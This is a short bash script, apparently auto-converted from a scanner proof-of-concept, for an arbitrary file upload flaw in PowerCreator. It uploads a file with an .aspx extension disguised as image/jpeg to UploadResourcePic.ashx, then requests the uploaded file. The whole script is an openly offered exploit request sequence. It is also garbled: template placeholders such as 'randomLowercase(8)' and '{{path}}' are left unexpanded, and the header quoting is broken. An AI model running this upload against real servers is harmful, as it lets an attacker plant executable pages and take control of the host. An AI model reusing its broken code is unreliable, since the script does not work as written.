#!/bin/bash
# Converted from pocs\powercreator-arbitrary-file-upload.yml

rand=$(( $RANDOM % (9999 - 1000) + 1000 ))
content="randomLowercase(8)"
randname="randomLowercase(4)"

echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe POST "$1/upload/UploadResourcePic.ashx?ResourceID=$rand" "Content-Disposition:form-data;name="file1";filename="$randname.aspx";" "Content-Type:multipart/form-data; boundary=---------------------------20873900192357278038549710136" "-----------------------------20873900192357278038549710136
Content-Disposition: form-data; name=\"file1\"; filename=\"$randname.aspx\"
Content-Type: image/jpeg

$content
-----------------------------20873900192357278038549710136--
"

echo "Using ./bin/httpie.exe to run rule r1..."
./bin/httpie.exe GET "$1/ResourcePic/{{path}}.ASPX"
